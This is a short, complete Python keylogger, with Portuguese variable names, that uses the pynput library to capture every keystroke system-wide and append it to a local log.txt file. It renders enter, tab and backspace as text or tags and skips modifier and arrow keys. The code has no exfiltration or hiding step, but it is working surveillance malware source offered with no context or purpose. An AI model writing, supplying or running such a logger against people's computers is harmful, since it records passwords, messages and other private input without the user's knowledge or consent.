from pynput import keyboard

LOG_PATH = "log.txt"

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.left,
    keyboard.Key.right,
    keyboard.Key.up,
    keyboard.Key.down,
}

ESPECIAIS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.backspace: "[BS]",
    keyboard.Key.esc: "[ESC]",
}


def format_key(key) -> str:
    if key in IGNORAR:
        return ""

    char = getattr(key, "char", None)
    if isinstance(char, str):
        return char

    if key in ESPECIAIS:
        return ESPECIAIS[key]

    return f"[{key.name}]" if hasattr(key, "name") else f"[{key}]"


def main():
    with open(LOG_PATH, "a", encoding="utf-8", buffering=1) as f:
        def on_press(key):
            texto = format_key(key)
            if texto:
                f.write(texto)

        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()


if __name__ == "__main__":
    main()